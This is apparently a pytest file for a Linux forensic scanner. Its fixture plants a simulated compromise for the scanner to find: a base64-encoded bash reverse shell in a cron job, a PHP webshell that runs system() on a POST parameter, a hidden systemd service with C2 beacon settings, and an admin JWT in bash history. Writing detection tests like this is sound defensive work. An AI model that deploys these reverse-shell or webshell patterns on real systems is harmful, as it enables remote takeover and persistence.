import base64
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from macdfir_sidecar.linux_artifacts import scan_linux_root


def rows(path: Path):
    return [json.loads(line) for line in path.read_text().splitlines() if line.strip()] if path.exists() else []


def b64url(value: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(value, separators=(",", ":")).encode()).decode().rstrip("=")


def test_botforge_style_linux_forensic_rows(tmp_path):
    root = tmp_path / "root"
    for directory in ["root/jlee", "etc/systemd/system", "etc/default", "var/log", "var/www/dashboard", "var/spool/cron/crontabs"]:
        (root / directory).mkdir(parents=True, exist_ok=True)
    token = b64url({"alg": "HS256", "typ": "JWT"}) + "." + b64url({"sub": "123", "username": "vex", "role": "admin", "iat": 1767225600, "exp": 1893456000}) + "." + "A" * 20
    (root / "root/jlee/.bash_history").write_text(f'curl -H "Authorization: Bearer {token}" http://localhost/api\n', encoding="utf-8")
    (root / "etc/systemd/system/nginx-notify.socket").write_text("[Socket]\nListenStream=8443\n\n[Install]\nWantedBy=sockets.target\n", encoding="utf-8")
    (root / "etc/systemd/system/audit-telemetry.service").write_text("[Service]\nEnvironmentFile=/etc/default/audit_telemetry\nExecStart=/usr/lib/x86_64-linux-gnu/.daemon_cache/telemetry_worker\n", encoding="utf-8")
    (root / "etc/default/audit_telemetry").write_text("C2_SECRET_BEACON_KEY=flag{beacon-secret}\nC2_ENDPOINT=198.51.100.19\n", encoding="utf-8")
    (root / "var/log/auth.log").write_text(
        "Dec 30 01:00:00 host sshd[1]: Failed password for invalid user x from 203.0.113.42 port 1 ssh2\n" * 5
        + "Dec 30 01:01:00 host sshd[1]: Failed password for root from 198.51.100.7 port 1 ssh2\n",
        encoding="utf-8",
    )
    (root / "var/www/dashboard/x.php").write_text('<?php $auth = "vex_a3f8c91b"; if(isset($_POST["cmd"]) && isset($_POST["auth"])) { system($_POST["cmd"]); } ?>', encoding="utf-8")
    payload = "bash -i >& /dev/tcp/198.51.100.99/8080 0>&1"
    encoded = base64.b64encode(payload.encode()).decode()
    (root / "var/spool/cron/crontabs/vex").write_text(f'0 */4 * * * echo "{encoded}" | base64 -d | bash\n', encoding="utf-8")

    output = tmp_path / "out"
    scan_linux_root(root, output)

    jwt_row = rows(output / "linux_tokens.jsonl")[0]
    assert jwt_row["expires_utc"] == "2030-01-01T00:00:00+00:00"
    assert jwt_row["username"] == "vex"
    assert Path(jwt_row["controlled_token_export"]).stat().st_mode & 0o777 == 0o600

    socket = next(row for row in rows(output / "linux_systemd_units.jsonl") if row.get("unit_name") == "nginx-notify.socket")
    assert socket["listen_ports"] == [8443]
    assert socket["activation_service"] == "nginx-notify.service"
    assert socket["activation_service_seen"] is False
    assert socket["interesting"] is True

    summary = next(row for row in rows(output / "linux_auth_events.jsonl") if row.get("record_type") == "failed_login_source_summary" and row.get("rank_by_failed_count") == 1)
    assert summary["source_ip"] == "203.0.113.42"
    assert summary["failed_count"] == 5

    php = next(row for row in rows(output / "linux_config_rows.jsonl") if row.get("config_type") == "php_webshell_analysis")
    assert php["auth_values"] == ["vex_a3f8c91b"]
    assert php["request_parameters"] == ["auth", "cmd"]
    assert php["dangerous_calls"] == ["system"]

    cron = next(row for row in rows(output / "linux_persistence.jsonl") if row.get("type") == "cron")
    assert cron["decoded_base64_command"] == payload
    assert cron["decoded_ips"] == ["198.51.100.99"]
    assert cron["reverse_shell"] is True

    service = next(row for row in rows(output / "linux_systemd_units.jsonl") if row.get("unit_name") == "audit-telemetry.service")
    assert service["hidden_exec_path"] is True
    assert service["resolved_environment_files"][0]["path"] == "/etc/default/audit_telemetry"
    env_rows = [row for row in rows(output / "linux_config_rows.jsonl") if row.get("config_type") == "systemd_environment_variable"]
    secret = next(row for row in env_rows if row["key"] == "C2_SECRET_BEACON_KEY")
    assert secret["value"] == "[controlled-export-redacted]"
    assert secret["value_sha256"]
    assert b"flag{beacon-secret}" in Path(secret["controlled_env_export"]).read_bytes()
    endpoint = next(row for row in env_rows if row["key"] == "C2_ENDPOINT")
    assert endpoint["value"] == "198.51.100.19"
    assert any(row["check"] == "systemd-hidden-executable-path" for row in rows(output / "linux_security_assessment.jsonl"))
